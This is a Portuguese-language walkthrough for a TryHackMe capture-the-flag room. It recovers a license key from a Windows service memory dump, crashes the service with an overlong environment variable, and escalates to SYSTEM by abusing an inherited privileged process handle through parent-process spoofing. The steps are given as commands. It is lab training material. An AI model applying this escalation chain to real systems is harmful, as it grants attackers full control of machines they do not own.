# Side Quest 4 - Hand-Me-Down

Este guia acompanha a sala [SQ4: Hand-Me-Down](https://tryhackme.com/room/sq4-hand-me-down-t18). O objetivo é recuperar a chave de licença deixada em um dump de memória e obter a prova de administrador do Windows. A primeira parte exige perícia no processo do serviço. A segunda explora um handle privilegiado herdado pelo aplicativo de bandeja do usuário.

Use a AttackBox do TryHackMe ou uma máquina Kali conectada à VPN da sala. A máquina própria ajuda a conservar os dumps, os executáveis auxiliares e o histórico dos comandos entre sessões. Os endereços IP e identificadores de processo dos exemplos devem ser substituídos pelos da sua instância. Os cinco arquivos auxiliares necessários estão na pasta [scripts](scripts): [sq4_modules.py](scripts/sq4_modules.py), [sq4_recover.py](scripts/sq4_recover.py), [sq4_fix_pe.py](scripts/sq4_fix_pe.py), [sq4_parent.c](scripts/sq4_parent.c) e [sq4_root.ps1](scripts/sq4_root.ps1). Os dumps e as DLLs recuperadas são gerados a partir da sua Lab Machine pelos comandos abaixo; o executável Windows é compilado do código-fonte incluído.

## 1. Acessar a máquina e localizar o dump

Inicie apenas a Lab Machine da sala e copie o IP mostrado pelo TryHackMe. Em um terminal do Kali, prepare uma pasta de trabalho e confirme o acesso RDP:

```bash
mkdir -p ~/sq4-hand-me-down
cd ~/sq4-hand-me-down
export TARGET='IP_DA_LAB_MACHINE'
nmap -Pn -sV -p 3389 "$TARGET"
```

Copie os cinco arquivos da pasta `scripts` deste guia para o diretório de trabalho. Se você clonou o repositório no Kali, execute:

```bash
cp /CAMINHO/DO/REPOSITORIO/series/advent-of-cyber/advent-of-cyber-2026-sidequest/scripts/sq4_* .
```

Conecte-se por RDP com a conta `testuser` e a senha fornecida pela sala. A opção `/drive` compartilha a pasta de trabalho com a VM Windows como `\\tsclient\sq4`:

```bash
xfreerdp3 /v:"$TARGET" /u:testuser /cert:tofu \
  /dynamic-resolution /drive:sq4,"$PWD"
```

Dentro da VM Windows, abra o PowerShell como `testuser`. Verifique a identidade e os arquivos de diagnóstico do agente:

```powershell
whoami
$dumpDir = 'C:\ProgramData\Timberline Systems\Device Health\crashdumps'
Get-ChildItem -LiteralPath $dumpDir |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

No início, a pasta contém um dump de `svchost.exe` gerado antes do seu acesso. Copie o mais recente para a pasta redirecionada. No teste, o nome original era `svchost.exe.4392.dmp`, mas o número do processo pode mudar:

```powershell
$initial = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $initial.FullName -Destination '\\tsclient\sq4\dump-inicial.dmp'
```

## 2. Recuperar a chave de licença

Volte ao terminal do Kali. O dump contém cadeias UTF-16LE. Procure a variável que guarda a chave de licença:

```bash
file dump-inicial.dmp
strings -a -el dump-inicial.dmp | grep 'TDHA_LICENCE_KEY='
```

O valor depois de `TDHA_LICENCE_KEY=` é a primeira prova. Insira apenas o valor da chave, sem o nome da variável, na pergunta correspondente da sala.

## 3. Reconstruir o módulo principal e identificar o gatilho

O dump também contém a DLL do serviço. O script `sq4_modules.py` lê o fluxo `ModuleListStream` do formato minidump e mostra o endereço base e o tamanho de cada módulo. O script `sq4_recover.py` reconstrói os bytes mapeados do módulo a partir dos fluxos de memória do dump. O `sq4_fix_pe.py` ajusta os ponteiros das seções para que `rabin2` reconheça a imagem recuperada:

```bash
python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore
read CORE_BASE CORE_SIZE _ < <(
  python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore | tail -n 1
)
python3 sq4_recover.py dump-inicial.dmp \
  "$CORE_BASE" "$CORE_SIZE" TimberlineHealthCore.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthCore.memory.bin TimberlineHealthCore.recovered.dll
file TimberlineHealthCore.recovered.dll
```

Confirme as referências relevantes no módulo recuperado:

```bash
rabin2 -zz TimberlineHealthCore.recovered.dll |
  grep -E 'TDHA_ASSET_TAG|TDHADEBUG|TimberlineHealthExt|TimberlineHealthTray'
rabin2 -i TimberlineHealthCore.recovered.dll |
  grep -E 'CreateEnvironmentBlock|lstrcpyW|LoadLibraryW|PathAppendW'
```

O serviço `TimberlineDHS` carrega essa DLL em um `svchost.exe` executado como LocalSystem. A rotina lê o ambiente do usuário e copia `TDHA_ASSET_TAG` sem verificar o comprimento para um buffer de 64 caracteres UTF-16. Uma entrada longa faz o serviço falhar e cria outro dump. Há ainda uma verificação da existência de `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. Quando esse arquivo existe, o serviço carrega `TimberlineHealthExt.dll` da pasta protegida do próprio agente e inicia o aplicativo de bandeja no modo de depuração.

Para acompanhar as instruções em um desmontador, abra o módulo com `r2 -A TimberlineHealthCore.recovered.dll`, procure as referências a `TDHA_ASSET_TAG` e `TDHADEBUG.log` com `iz` e `axt`, e examine as funções com `pdf`. Os endereços virtuais podem mudar entre instâncias por causa do ASLR.

## 4. Ativar a extensão e obter um dump com ela carregada

Na VM Windows, o diretório `logs` permite que `testuser` crie arquivos. Crie o arquivo que liga o modo de depuração:

```powershell
$debugLog = 'C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log'
if (-not (Test-Path -LiteralPath $debugLog)) {
    New-Item -ItemType File -Path $debugLog | Out-Null
}
Get-Item -LiteralPath $debugLog | Select-Object FullName,Length
```

Para confirmar que a extensão foi carregada, gere um novo dump com a variável de ambiente vulnerável. Defina 80 caracteres `A` no ambiente do usuário e aguarde a próxima execução do serviço:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', ('A' * 80), 'User')
Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

Quando aparecer um dump com data posterior à criação de `TDHADEBUG.log`, remova a variável para cessar as falhas repetidas do serviço. Copie o novo dump para o Kali:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', $null, 'User')
$latest = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $latest.FullName -Destination '\\tsclient\sq4\dump-debug.dmp'
```

Se o dump novo não aparecer após o próximo ciclo, encerre e reabra a sessão RDP para atualizar o ambiente do usuário e confira novamente a pasta. No teste, a segunda captura tinha outro PID e foi criada depois da ativação do log.

## 5. Analisar a herança de handle

No Kali, localize `TimberlineHealthExt.dll` no segundo dump e reconstrua sua imagem:

```bash
python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt
read EXT_BASE EXT_SIZE _ < <(
  python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt | tail -n 1
)
python3 sq4_recover.py dump-debug.dmp \
  "$EXT_BASE" "$EXT_SIZE" TimberlineHealthExt.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthExt.memory.bin TimberlineHealthExt.recovered.dll
rabin2 -E TimberlineHealthExt.recovered.dll
rabin2 -i TimberlineHealthExt.recovered.dll |
  grep -E 'OpenProcess|SetHandleInformation|CreateProcessAsUserW'
```

A função exportada `ExtStartSession` abre o **próprio processo SYSTEM** com `OpenProcess(PROCESS_ALL_ACCESS, TRUE, GetCurrentProcessId())`. Em seguida, marca esse handle como herdável com `SetHandleInformation(..., HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT)`. Por fim, chama `CreateProcessAsUserW` com o token de `testuser`, o comando `TimberlineHealthTray.exe /debug` e `bInheritHandles=TRUE`.

O processo de bandeja continua sendo de `testuser`, mas herda um handle com acesso total ao `svchost.exe` do serviço. Essa é a falha de escalonamento. O programa auxiliar `sq4_parent.c` enumera os handles do processo de bandeja, duplica o handle herdado e informa esse processo SYSTEM como pai de um novo PowerShell por meio de `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`. O filho recebe o token SYSTEM; a identidade deve ser confirmada antes de confiar na prova final.

## 6. Compilar o auxiliar e executar a coleta como SYSTEM

Compile o programa no Kali com MinGW-w64:

```bash
x86_64-w64-mingw32-gcc -O2 -s \
  -o sq4_parent.exe sq4_parent.c
file sq4_parent.exe
```

Os arquivos `sq4_parent.exe` e `sq4_root.ps1` agora estão na pasta redirecionada. Copie-os para uma pasta do usuário Windows. O auxiliar aceita caminhos com espaços:

```powershell
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_parent.exe' -Destination "$env:USERPROFILE\Downloads\sq4_parent.exe"
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_root.ps1' -Destination "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

Identifique a instância de `TimberlineHealthTray.exe` iniciada depois do gatilho de depuração. Em geral, ela é a mais recente:

```powershell
Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object Id,StartTime,Path
$tray = Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object -First 1
$tray.Id
```

Execute o auxiliar apontando para o PID do aplicativo de bandeja e o script de coleta:

```powershell
& "$env:USERPROFILE\Downloads\sq4_parent.exe" $tray.Id "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

O programa deve mostrar um handle candidato com acesso ao `svchost.exe` e a criação de um processo filho. Os PIDs e o valor do handle variam. O script `sq4_root.ps1` grava `IDENTITY=...`, `FILE=...` e `FLAG=...` em `C:\Users\testuser\Desktop\sq4_root_result.txt`. Leia o arquivo e confira a identidade e a origem da prova:

```powershell
Get-Content -LiteralPath "$env:USERPROFILE\Desktop\sq4_root_result.txt"
```

O resultado esperado identifica `nt authority\system` e o arquivo `C:\Users\Administrator\Desktop\flag.txt`. Envie à segunda pergunta somente o valor que aparece após `FLAG=`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Chave recuperada do dump de memória | `THM{cr4...}` |
| 1 | 2 | Prova de administrador do Windows | `THM{4_d...}` |

## Arquivos auxiliares

- [sq4_modules.py](scripts/sq4_modules.py) - lista os módulos registrados em um minidump.
- [sq4_recover.py](scripts/sq4_recover.py) - extrai a imagem de uma DLL da memória capturada.
- [sq4_fix_pe.py](scripts/sq4_fix_pe.py) - ajusta os ponteiros de seção da imagem mapeada para análise estática.
- [sq4_parent.c](scripts/sq4_parent.c) - localiza o handle privilegiado herdado e inicia o processo filho com o pai SYSTEM.
- [sq4_root.ps1](scripts/sq4_root.ps1) - confirma a identidade e localiza a prova de administrador.
